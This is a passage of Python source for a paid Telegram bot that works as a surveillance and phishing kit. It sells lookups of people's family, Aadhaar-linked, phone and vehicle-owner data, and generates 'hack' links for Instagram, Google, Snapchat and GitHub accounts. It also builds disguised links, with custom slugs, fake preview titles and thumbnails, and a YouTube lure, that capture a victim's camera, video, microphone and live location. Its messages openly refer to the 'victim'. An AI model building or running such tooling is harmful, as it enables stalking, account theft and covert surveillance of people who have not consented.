        res = requests.get(url, timeout=10)
        data = res.json()
        if isinstance(data, dict):
            data["Credits"] = "@GOD_AYUSH"
            data["credits"] = "@GOD_AYUSH"
            data["credit"] = "@GOD_AYUSH"
            data["developer"] = "@GOD_AYUSH"
        f = json.dumps(data, indent=2, ensure_ascii=False)
        if len(f) > 3200:
            f = f[:3200] + "\n...[truncated]"
        bot.send_message(message.chat.id, f"<blockquote>📊 <b>Result</b>\n<code>{html.escape(f)}</code>\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))
    except Exception as e:
        bot.send_message(message.chat.id, f"<blockquote>❌ API error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))

@bot.message_handler(func=lambda m: m.text == BTN_FAMILY_INFO)
def family_info_start(message):
    if not check_feature_access(message, "family_info"):
        return
    cost = get_cmd_cost("family_info")
    if not has_active_plan(message.from_user.id):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ No plan. Cost: {cost}\n{DEV_TAG}</blockquote>")
        send_price_menu(message.chat.id)
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>👨‍👩‍👧‍👦 Family Info\nQuery:\nCost: {cost}\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, process_family_info_lookup)

def process_family_info_lookup(message):
    nav = [BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_PREM_BACK, BTN_CAMERA, BTN_AUDIO, BTN_LOCATION, BTN_LIVE_LOC, BTN_NUM_INFO, BTN_FAMILY_INFO, BTN_TG_INFO, BTN_PRICE, BTN_REDEEM, BTN_BALANCE, BTN_PAGE, BTN_ADMIN]
    if message.text in nav:
        send_home_dashboard(message.chat.id, message.from_user)
        return
    query = (message.text or "").strip()
    uid = str(message.from_user.id)
    if int(uid) != ADMIN_ID and is_query_protected(query):
        bot.send_message(
            message.chat.id,
            f"<blockquote>🛡️ <b>Protected Data!</b>\nYe Aadhaar / ID Admin dwara protected hai. Iski details nahi nikali ja sakti.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    if not deduct_tokens_for_cmd(uid, "family_info"):
        bot.send_message(message.chat.id, f"<blockquote>❌ Insufficient!\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))
        return
    bot.send_chat_action(message.chat.id, 'typing')
    try:
        url = f"https://x-trace-osinist-api-pannell.vercel.app/apis/family?key=@GOD_AYUSH&query={query}"
        res = requests.get(url, timeout=10)
        data = res.json()
        if isinstance(data, dict):
            data["Credits"] = "@GOD_AYUSH"
            data["credits"] = "@GOD_AYUSH"
            data["credit"] = "@GOD_AYUSH"
            data["developer"] = "@GOD_AYUSH"
        f = json.dumps(data, indent=2, ensure_ascii=False)
        if len(f) > 3800:
            f = f[:3800] + "\n...[truncated]"
        bot.send_message(message.chat.id, f"<blockquote>📊 <b>Result</b>\n<code>{html.escape(f)}</code>\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))
    except Exception as e:
        bot.send_message(message.chat.id, f"<blockquote>❌ API error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))

def _clean_api_credits(obj):
    if isinstance(obj, dict):
        cleaned = {}
        for k, v in obj.items():
            kl = str(k).lower()
            if kl in ("credit", "credits"):
                cleaned[k] = "AYUSH"
            elif kl == "developer":
                cleaned[k] = "@GOD_AYUSH"
            else:
                cleaned[k] = _clean_api_credits(v)
        return cleaned
    elif isinstance(obj, list):
        return [_clean_api_credits(item) for item in obj]
    return obj

@bot.message_handler(func=lambda m: m.text == BTN_TG_INFO)
def tg_info_start(message):
    if not check_feature_access(message, "tg_info"):
        return
    cost = get_cmd_cost("tg_info")
    if not has_active_plan(message.from_user.id):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ No plan. Cost: {cost}\n{DEV_TAG}</blockquote>")
        send_price_menu(message.chat.id)
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>📲 TG To Num\nTelegram username / ID / query bhejein:\nCost: {cost}\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_tg_info_lookup)

def process_tg_info_lookup(message):
    nav = [
        BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_PREM_BACK, BTN_CAMERA, BTN_AUDIO,
        BTN_LOCATION, BTN_LIVE_LOC, BTN_NUM_INFO, BTN_FAMILY_INFO, BTN_TG_INFO,
        BTN_PRICE, BTN_REDEEM, BTN_BALANCE, BTN_PAGE, BTN_ADMIN
    ]
    if message.text in nav:
        send_home_dashboard(message.chat.id, message.from_user)
        return
    query = (message.text or "").strip()
    if not query:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Valid query bhejein.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    uid = str(message.from_user.id)
    if int(uid) != ADMIN_ID and is_query_protected(query):
        bot.send_message(
            message.chat.id,
            f"<blockquote>🛡️ <b>Protected Data!</b>\nYe Username / ID Admin dwara protected hai. Iski details nahi nikali ja sakti.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    if not deduct_tokens_for_cmd(uid, "tg_info"):
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Insufficient!\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    bot.send_chat_action(message.chat.id, 'typing')
    try:
        url = f"http://shuruuuapi.in/tg_info?key=Ayuushbhaii&query={query}"
        res = requests.get(url, timeout=15)
        data = res.json()
        data = _clean_api_credits(data)
        if isinstance(data, dict):
            data["credit"] = "AYUSH"
            data["developer"] = "@GOD_AYUSH"
        f = json.dumps(data, indent=2, ensure_ascii=False)
        if len(f) > 3200:
            f = f[:3200] + "\n...[truncated]"
        bot.send_message(
            message.chat.id,
            f"<blockquote>📊 <b>TG To Num Result</b>\n<code>{html.escape(f)}</code>\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
    except Exception as e:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ API error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )

@bot.message_handler(func=lambda m: m.text == BTN_VEH_NUM)
def vehicle_num_start(message):
    if not check_feature_access(message, "vehicle_num"):
        return
    cost = get_cmd_cost("vehicle_num")
    if not has_active_plan(message.from_user.id):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ No plan. Cost: {cost}\n{DEV_TAG}</blockquote>")
        send_price_menu(message.chat.id)
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>🚘 <b>Vehicle To Num</b>\nVehicle Registration Number bhejein (e.g. <code>UP86AB1234</code>):\nCost: {cost}\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_vehicle_num_lookup)

def process_vehicle_num_lookup(message):
    nav = [
        BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_PREM_BACK, BTN_CAMERA, BTN_AUDIO,
        BTN_LOCATION, BTN_LIVE_LOC, BTN_NUM_INFO, BTN_FAMILY_INFO, BTN_TG_INFO,
        BTN_VEH_NUM, BTN_VEH_INFO, BTN_PRICE, BTN_REDEEM, BTN_BALANCE, BTN_PAGE, BTN_ADMIN
    ]
    if message.text in nav:
        send_home_dashboard(message.chat.id, message.from_user)
        return
    query = re.sub(r"\s+", "", (message.text or "")).upper()
    if not query:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Valid vehicle number bhejein.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    uid = str(message.from_user.id)
    if int(uid) != ADMIN_ID and is_query_protected(query):
        bot.send_message(
            message.chat.id,
            f"<blockquote>🛡️ <b>Protected Data!</b>\nYe Vehicle Number Admin dwara protected hai. Iski details nahi nikali ja sakti.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    if not deduct_tokens_for_cmd(uid, "vehicle_num"):
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Insufficient!\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    bot.send_chat_action(message.chat.id, 'typing')
    try:
        url = f"https://vehical-to-number.vercel.app/api/lookup?rc={query}"
        res = requests.get(url, timeout=15)
        data = res.json()
        data = _clean_api_credits(data)
        if isinstance(data, dict):
            if "credit" in data:
                data["credit"] = "AYUSH"
            if "credits" in data:
                data["credits"] = "AYUSH"
            if "developer" in data:
                data["developer"] = "@GOD_AYUSH"
            if "credit" not in data and "credits" not in data:
                data["credit"] = "AYUSH"
            if "developer" not in data:
                data["developer"] = "@GOD_AYUSH"
        f = json.dumps(data, indent=2, ensure_ascii=False)
        if len(f) > 3200:
            f = f[:3200] + "\n...[truncated]"
        bot.send_message(
            message.chat.id,
            f"<blockquote>📊 <b>Vehicle To Num Result</b>\n<code>{html.escape(f)}</code>\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
    except Exception as e:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ API error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )

@bot.message_handler(func=lambda m: m.text == BTN_VEH_INFO)
def vehicle_info_start(message):
    if not check_feature_access(message, "vehicle_info"):
        return
    cost = get_cmd_cost("vehicle_info")
    if not has_active_plan(message.from_user.id):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ No plan. Cost: {cost}\n{DEV_TAG}</blockquote>")
        send_price_menu(message.chat.id)
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>🚗 <b>Vehicle To Info</b>\nVehicle Registration Number bhejein (e.g. <code>UP86AB1234</code>):\nCost: {cost}\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_vehicle_info_lookup)

def process_vehicle_info_lookup(message):
    nav = [
        BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_PREM_BACK, BTN_CAMERA, BTN_AUDIO,
        BTN_LOCATION, BTN_LIVE_LOC, BTN_NUM_INFO, BTN_FAMILY_INFO, BTN_TG_INFO,
        BTN_VEH_NUM, BTN_VEH_INFO, BTN_PRICE, BTN_REDEEM, BTN_BALANCE, BTN_PAGE, BTN_ADMIN
    ]
    if message.text in nav:
        send_home_dashboard(message.chat.id, message.from_user)
        return
    query = re.sub(r"\s+", "", (message.text or "")).upper()
    if not query:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Valid vehicle number bhejein.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    uid = str(message.from_user.id)
    if int(uid) != ADMIN_ID and is_query_protected(query):
        bot.send_message(
            message.chat.id,
            f"<blockquote>🛡️ <b>Protected Data!</b>\nYe Vehicle Number Admin dwara protected hai. Iski details nahi nikali ja sakti.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    if not deduct_tokens_for_cmd(uid, "vehicle_info"):
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Insufficient!\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    bot.send_chat_action(message.chat.id, 'typing')
    try:
        url = f"https://vehical-info-by-ayush.vercel.app/?rc_number={query}"
        res = requests.get(url, timeout=15)
        data = res.json()
        data = _clean_api_credits(data)
        if isinstance(data, dict):
            if "credit" in data:
                data["credit"] = "AYUSH"
            if "credits" in data:
                data["credits"] = "AYUSH"
            if "developer" in data:
                data["developer"] = "@GOD_AYUSH"
            if "credit" not in data and "credits" not in data:
                data["credit"] = "AYUSH"
            if "developer" not in data:
                data["developer"] = "@GOD_AYUSH"
        f = json.dumps(data, indent=2, ensure_ascii=False)
        if len(f) > 3200:
            f = f[:3200] + "\n...[truncated]"
        bot.send_message(
            message.chat.id,
            f"<blockquote>📊 <b>Vehicle To Info Result</b>\n<code>{html.escape(f)}</code>\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
    except Exception as e:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ API error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )

@bot.message_handler(func=lambda m: m.text == BTN_CAMERA)
def camera_options(m):
    if not check_feature_access(m, "camera"):
        return
    bot.send_message(m.chat.id, f"<blockquote>📷 Camera:\n{DEV_TAG}</blockquote>", reply_markup=get_camera_menu())

def handle_media_request(message, endpoint, label, cmd_key="camera"):
    if not deduct_tokens_for_cmd(message.from_user.id, cmd_key):
        bot.send_message(message.chat.id, f"<blockquote>❌ Need {get_cmd_cost(cmd_key)}\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/{endpoint}?chat_id={message.chat.id}"
    bot.send_message(message.chat.id, f"<blockquote>🔗 <b>{label}:</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_FRONT_CAM)
def front_cam(m):
    handle_media_request(m, "Ayush-wab", "Front Camera", "camera")

@bot.message_handler(func=lambda m: m.text == BTN_BACK_CAM)
def back_cam(m):
    handle_media_request(m, "Ayush-wab-1", "Back Camera", "camera")

@bot.message_handler(func=lambda m: m.text == BTN_FRONT_VID)
def front_vid(m):
    handle_media_request(m, "Ayush-wab-2", "Front Video", "camera")

@bot.message_handler(func=lambda m: m.text == BTN_BACK_VID)
def back_vid(m):
    handle_media_request(m, "Ayush-wab-3", "Back Video", "camera")

@bot.message_handler(func=lambda m: m.text == BTN_AUDIO)
def audio_btn(m):
    if not check_feature_access(m, "audio"):
        return
    if not deduct_tokens_for_cmd(m.from_user.id, "audio"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient.\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/Ayush-wab-4?chat_id={m.chat.id}"
    bot.send_message(m.chat.id, f"<blockquote>🔗 <b>Audio Link:</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_LOCATION)
def location_btn(m):
    if not check_feature_access(m, "location"):
        return
    if not deduct_tokens_for_cmd(m.from_user.id, "location"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient.\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/Ayush-wab-5?chat_id={m.chat.id}"
    bot.send_message(m.chat.id, f"<blockquote>🔗 <b>Location Link:</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_LIVE_LOC)
def live_location_btn(m):
    if not check_feature_access(m, "live_location"):
        return
    if not deduct_tokens_for_cmd(m.from_user.id, "live_location"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient.\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/Ayush-wab-6?chat_id={m.chat.id}"
    bot.send_message(m.chat.id, f"<blockquote>🔗 <b>Live Location Link:</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

# ----------------- HACK BUTTONS -----------------
def _generate_hack_link(message, platform, cmd_key, label):
    if not check_feature_access(message, cmd_key):
        return
    cost = get_cmd_cost(cmd_key)
    if not has_active_plan(message.from_user.id):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ No plan. Cost: {cost}\n{DEV_TAG}</blockquote>")
        send_price_menu(message.chat.id)
        return
    if not deduct_tokens_for_cmd(message.from_user.id, cmd_key):
        bot.send_message(message.chat.id, f"<blockquote>❌ Need {cost}\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/{platform}-hack?chat_id={message.chat.id}"
    bot.send_message(message.chat.id, f"<blockquote>{label} <b>Hack Link:</b>\n\n{link}\n\nCost: {cost}\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_INSTA_HACK)
def insta_hack_btn(m):
    if not has_premium_plan(m.from_user.id):
        return
    _generate_hack_link(m, "insta", "insta_hack", "📸 Instagram")

@bot.message_handler(func=lambda m: m.text == BTN_GOOGLE_HACK)
def google_hack_btn(m):
    if not has_premium_plan(m.from_user.id):
        return
    _generate_hack_link(m, "google", "google_hack", "🔍 Google")

@bot.message_handler(func=lambda m: m.text == BTN_PREM_SNAP)
def prem_snap_btn(m):
    if not has_premium_plan(m.from_user.id):
        return
    _generate_hack_link(m, "snap", "snap_hack", "👻 Snapchat")

@bot.message_handler(func=lambda m: m.text == BTN_PREM_GITHUB)
def prem_github_btn(m):
    if not has_premium_plan(m.from_user.id):
        return
    _generate_hack_link(m, "github", "github_hack", "🐙 Github")

_crush_bot_username = None

@bot.message_handler(func=lambda m: m.text == BTN_PREM_CRUSH)
def prem_crush_btn(m):
    global _crush_bot_username

    if not has_premium_plan(m.from_user.id):
        return

    if crush_bot is None:
        bot.send_message(m.chat.id, f"<blockquote>❌ Crush feature disabled.\n{DEV_TAG}</blockquote>")
        return

    if not deduct_tokens_for_cmd(m.from_user.id, "crush_contact"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient Tokens.\n{DEV_TAG}</blockquote>")
        return

    try:
        if not _crush_bot_username:
            bot_info = crush_bot.get_me()
            _crush_bot_username = bot_info.username

        link = f"https://t.me/{_crush_bot_username}?start=link_{m.from_user.id}"
        bot.send_message(
            m.chat.id,
            f"<blockquote>💖 <b>Crush Contact Link:</b>\n\n{link}\n\n"
            f"Is link ko apni crush ko bhejein. Jaise hi wo start karegi, uska contact aapko mil jayega!\n{DEV_TAG}</blockquote>",
            disable_web_page_preview=True
        )
    except Exception as e:
        if "429" in str(e):
            bot.send_message(m.chat.id, f"<blockquote>⏳ Thoda intezaar karein... Telegram ne limit laga di hai. 5-10 second baad try karein.\n{DEV_TAG}</blockquote>")
        else:
            bot.send_message(m.chat.id, f"<blockquote>❌ Crush Bot error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>")

# ============================================================
# PREMIUM HACKING
# ============================================================
PREMIUM_ITEMS = {
    "camera_front":     {"label": "Front Camera",   "icon": "📷", "facing": "user",        "video": False, "perm": "camera"},
    "camera_back":      {"label": "Back Camera",    "icon": "📷", "facing": "environment", "video": False, "perm": "camera"},
    "camera_front_vid": {"label": "Front 8s Video", "icon": "🎥", "facing": "user",        "video": True,  "perm": "camera+mic"},
    "camera_back_vid":  {"label": "Back 8s Video",  "icon": "🎥", "facing": "environment", "video": True,  "perm": "camera+mic"},
    "audio":            {"label": "Audio Hack",     "icon": "🎙", "facing": "user",        "video": False, "perm": "mic"},
    "location":         {"label": "Location Hack",  "icon": "📍", "facing": "user",        "video": False, "perm": "location"},
    "live_location":    {"label": "Live Location",  "icon": "📍", "facing": "user",        "video": False, "perm": "location"},
}

@bot.message_handler(func=lambda m: m.text == BTN_PREMIUM)
def premium_menu_open(m):
    if not check_feature_access(m, "premium"):
        return
    if not has_premium_plan(m.from_user.id):
        db = load_db()
        price = db["settings"].get("premium_price", 1000)
        days = db["settings"].get("premium_days", 30)
        mk = types.InlineKeyboardMarkup()
        mk.add(types.InlineKeyboardButton("💳 Buy Premium Now", callback_data="buy_premium"))
        bot.send_message(
            m.chat.id,
            f"<blockquote>🔒 <b>Premium Hacking Locked</b>\n\n"
            f"📸 Photo To Detail\n📂 Call History Audit\n🖼 Gallery Access\n📇 Contact Access\n📡 Phone Hack & Net\n"
            f"📷 Camera (Front/Back/Video)\n🎙 Audio\n📍 Location & Live Location\n\n"
            f"💰 ₹{price} / {days} Days\n{DEV_TAG}</blockquote>",
            reply_markup=mk
        )
        return
    bot.send_message(
        m.chat.id,
        f"<blockquote>🔥 <b>PREMIUM HACKING</b>\nFeature select karo → YouTube link do → VideoHub link milega (ya direct tool use karo).\n{DEV_TAG}</blockquote>",
        reply_markup=get_premium_menu(m.from_user.id)
    )

@bot.message_handler(func=lambda m: m.text == BTN_PREM_CAMERA)
def prem_camera_click(m):
    if not check_feature_access(m, "premium") or not has_premium_plan(m.from_user.id):
        return
    bot.send_message(m.chat.id, f"<blockquote>📷 Camera type:\n{DEV_TAG}</blockquote>", reply_markup=get_premium_camera_menu())

@bot.message_handler(func=lambda m: m.text in [BTN_PREM_CAM_FRONT, BTN_PREM_CAM_BACK,
                                                BTN_PREM_CAM_FRONT_VID, BTN_PREM_CAM_BACK_VID])
def prem_camera_sub(m):
    if not has_premium_plan(m.from_user.id):
        return
    key = {
        BTN_PREM_CAM_FRONT: "camera_front",
        BTN_PREM_CAM_BACK: "camera_back",
        BTN_PREM_CAM_FRONT_VID: "camera_front_vid",
        BTN_PREM_CAM_BACK_VID: "camera_back_vid"
    }[m.text]
    _prem_ask_youtube(m, key)

@bot.message_handler(func=lambda m: m.text in [BTN_PREM_AUDIO, BTN_PREM_LOCATION, BTN_PREM_LIVE_LOC])
def prem_other_btn(m):
    if not has_premium_plan(m.from_user.id):
        return
    key = {
        BTN_PREM_AUDIO: "audio",
        BTN_PREM_LOCATION: "location",
        BTN_PREM_LIVE_LOC: "live_location"
    }[m.text]
    _prem_ask_youtube(m, key)

def _prem_ask_youtube(message, item_key):
    item = PREMIUM_ITEMS[item_key]
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>{item['icon']} <b>{item['label']} (Premium)</b>\n\n"
        f"YouTube video ka link paste karo:\n"
        f"<code>https://youtu.be/VIDEO_ID</code>\n"
        f"Ya <code>https://youtube.com/watch?v=VIDEO_ID</code>\n\n"
        f"Wahi video victim ke VideoHub page pe chalegi.\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, _prem_process_youtube, item_key)

def _extract_yt_id(url):
    url = (url or "").strip()
    patterns = [
        "youtu.be/", "youtube.com/watch?v=", "youtube.com/shorts/",
        "youtube.com/embed/", "m.youtube.com/watch?v=", "youtube.com/live/"
    ]
    for p in patterns:
        if p in url:
            vid = url.split(p)[1]
            for sep in ["?", "&", "/", "#"]:
                vid = vid.split(sep)[0]
            if len(vid) >= 6:
                return vid
    match = re.search(r"([A-Za-z0-9_-]{11})", url)
    return match.group(1) if match else None

PREM_LINK_DRAFTS = {}

def _finalize_premium_link(chat_id, uid, item_key, vid, custom_slug=None, og_title=None, og_image=None, exp_minutes=0, one_time=False):
    item = PREMIUM_ITEMS[item_key]
    link_id = uuid.uuid4().hex[:12]
    expires_at = None
    if exp_minutes and exp_minutes > 0:
        expires_at = (datetime.now() + timedelta(minutes=exp_minutes)).strftime("%Y-%m-%d %H:%M:%S")
    db = load_db()
    db["premium_links"][link_id] = {
        "uid": str(uid),
        "yt_id": vid,
        "item": item_key,
        "label": item["label"],
        "created": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "captures": [],
        "custom_slug": custom_slug,
        "og_title": og_title,
        "og_image": og_image,
        "expires_at": expires_at,
        "one_time": bool(one_time),
        "opened_count": 0
    }
    save_db(db)

    if custom_slug:
        link = f"{SERVER_URL}/v/{custom_slug}"
    else:
        link = f"{SERVER_URL}/hunter-ayush?chat_id={uid}&lid={link_id}"

    extra_lines = []
    if custom_slug:
        extra_lines.append(f"🎭 Custom Slug: <code>/v/{html.escape(custom_slug)}</code>")
    if og_title:
        extra_lines.append(f"📝 Preview Title: <b>{html.escape(og_title)}</b>")
    if og_image:
        extra_lines.append("🖼 Custom Thumbnail: <b>Added ✅</b>")
    if expires_at:
        extra_lines.append(f"⏳ Expires At: <code>{expires_at}</code>")
    if one_time:
        extra_lines.append("🔒 Mode: <b>1-Time Open Only</b>")
    extra_block = ("\n" + "\n".join(extra_lines)) if extra_lines else ""

    bot.send_message(
        chat_id,
        f"<blockquote>{item['icon']} <b>{item['label']} Link Ready</b>\n\n"
        f"🎥 Video: <code>{vid}</code>{extra_block}\n"
        f"🔗 {link}\n\n"
        f"Victim open karega → permission → capture → VideoHub (video play + search).\n{DEV_TAG}</blockquote>",
        reply_markup=get_premium_menu(uid),
        disable_web_page_preview=True
    )

def _prem_process_youtube(message, item_key):
    if message.text in [BTN_BACK_HOME, BTN_PREM_BACK, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, f"<blockquote>🔥 <b>PREMIUM HACKING</b>\n{DEV_TAG}</blockquote>", reply_markup=get_premium_menu(message.from_user.id))
        return
    vid = _extract_yt_id(message.text or "")
    if not vid:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Valid YouTube link nahi mila.\n{DEV_TAG}</blockquote>",
            reply_markup=get_premium_menu(message.from_user.id)
        )
        return

    uid = str(message.from_user.id)
    PREM_LINK_DRAFTS[uid] = {
        "item_key": item_key,
        "vid": vid,
        "custom_slug": None,
        "og_title": None,
        "og_image": None,
        "exp_minutes": 0,
        "one_time": False
    }
    mk = types.InlineKeyboardMarkup(row_width=2)
    mk.add(
        types.InlineKeyboardButton("✏️ Edit Link / Image", callback_data="premlink_edit"),
        types.InlineKeyboardButton("⏭ Skip", callback_data="premlink_skip")
    )
    bot.send_message(
        message.chat.id,
        f"<blockquote>🎬 <b>YouTube Video Set:</b> <code>{vid}</code>\n\n"
        f"Kya aap link ko customize karna chahte hain (Custom URL Slug, Preview Title, Thumbnail Image, Auto-Expire / 1-Time View)?\n\n"
        f"• <b>Edit Link / Image</b> dabayein customize karne ke liye\n"
        f"• <b>Skip</b> dabayein direct normal premium link banane ke liye\n{DEV_TAG}</blockquote>",
        reply_markup=mk
    )

@bot.callback_query_handler(func=lambda c: c.data in ("premlink_skip", "premlink_edit"))
def cb_premlink_choice(call):
    uid = str(call.from_user.id)
    draft = PREM_LINK_DRAFTS.get(uid)
    if not draft:
        bot.answer_callback_query(call.id, "Session expired, dobara try karein.", show_alert=True)
        return
    bot.answer_callback_query(call.id)
    try:
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    except Exception:
        pass
    if call.data == "premlink_skip":
        PREM_LINK_DRAFTS.pop(uid, None)
        _finalize_premium_link(call.message.chat.id, uid, draft["item_key"], draft["vid"])
    else:
        msg = bot.send_message(
            call.message.chat.id,
            f"<blockquote>🎭 <b>Step 1/4: Custom Link Name (Slug)</b>\n\n"
            f"Apne link ke liye custom naam likhein (e.g. <code>viral-video</code> ya <code>free-jio-5g</code>)\n"
            f"Link banega: <code>{SERVER_URL}/v/aapka-naam</code>\n\n"
            f"Ya <code>skip</code> likhein auto-name ke liye:\n{DEV_TAG}</blockquote>"
        )
        bot.register_next_step_handler(msg, _premlink_step_slug)

def _premlink_step_slug(message):
    uid = str(message.from_user.id)
    draft = PREM_LINK_DRAFTS.get(uid)
    if not draft:
        send_home_dashboard(message.chat.id, message.from_user)
        return
    if message.text in [BTN_BACK_HOME, BTN_PREM_BACK, BTN_BACK_ADMIN, "Back to home"]:
        PREM_LINK_DRAFTS.pop(uid, None)
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_premium_menu(uid))
        return
    txt = (message.text or "").strip()
    if txt.lower() == "skip":
        draft["custom_slug"] = uuid.uuid4().hex[:7]
    else:
        slug = re.sub(r"[^a-zA-Z0-9_-]", "-", txt).strip("-").lower()[:40]
        if not slug:
            slug = uuid.uuid4().hex[:7]
        db = load_db()
        taken = {str(v.get("custom_slug") or "").lower() for v in db.get("premium_links", {}).values()}
        if slug in taken:
            slug = f"{slug}-{random.randint(10, 99)}"
        draft["custom_slug"] = slug

    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>📝 <b>Step 2/4: Preview Title</b>\n\n"
        f"Share karne par card me kya Title dikhe? (e.g. <code>Watch Exclusive Viral Video 2026</code>)\n\n"
        f"Ya <code>skip</code> likhein default YouTube title ke liye:\n{DEV_TAG}</blockquote>"
    )
    bot.register_next_step_handler(msg, _premlink_step_title)

def _premlink_step_title(message):
    uid = str(message.from_user.id)
    draft = PREM_LINK_DRAFTS.get(uid)
    if not draft:
        send_home_dashboard(message.chat.id, message.from_user)
        return
    if message.text in [BTN_BACK_HOME, BTN_PREM_BACK, BTN_BACK_ADMIN, "Back to home"]:
        PREM_LINK_DRAFTS.pop(uid, None)
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_premium_menu(uid))
        return
    txt = (message.text or "").strip()
    if txt and txt.lower() != "skip":
        draft["og_title"] = txt[:120]

    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>🖼 <b>Step 3/4: Preview Thumbnail Image</b>\n\n"
        f"Link preview me dikhane ke liye koi <b>Photo bhejein</b> ya direct <b>Image URL</b> (<code>https://...</code>) paste karein.\n\n"
        f"Ya <code>skip</code> likhein default YouTube thumbnail ke liye:\n{DEV_TAG}</blockquote>"
    )
    bot.register_next_step_handler(msg, _premlink_step_image)

def _premlink_step_image(message):
    uid = str(message.from_user.id)
    draft = PREM_LINK_DRAFTS.get(uid)
    if not draft:
        send_home_dashboard(message.chat.id, message.from_user)
        return
    if message.text in [BTN_BACK_HOME, BTN_PREM_BACK, BTN_BACK_ADMIN, "Back to home"]:
        PREM_LINK_DRAFTS.pop(uid, None)
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_premium_menu(uid))
        return

    if message.photo:
        try:
            fid = message.photo[-1].file_id
            fi = bot.get_file(fid)
            downloaded = bot.download_file(fi.file_path)
            b64_img = base64.b64encode(downloaded).decode("ascii")
            draft["og_image"] = f"data:image/jpeg;base64,{b64_img}"
        except Exception:
            pass
    elif message.text:
        txt = message.text.strip()
        if txt.lower() != "skip" and txt.startswith("http"):
            draft["og_image"] = txt

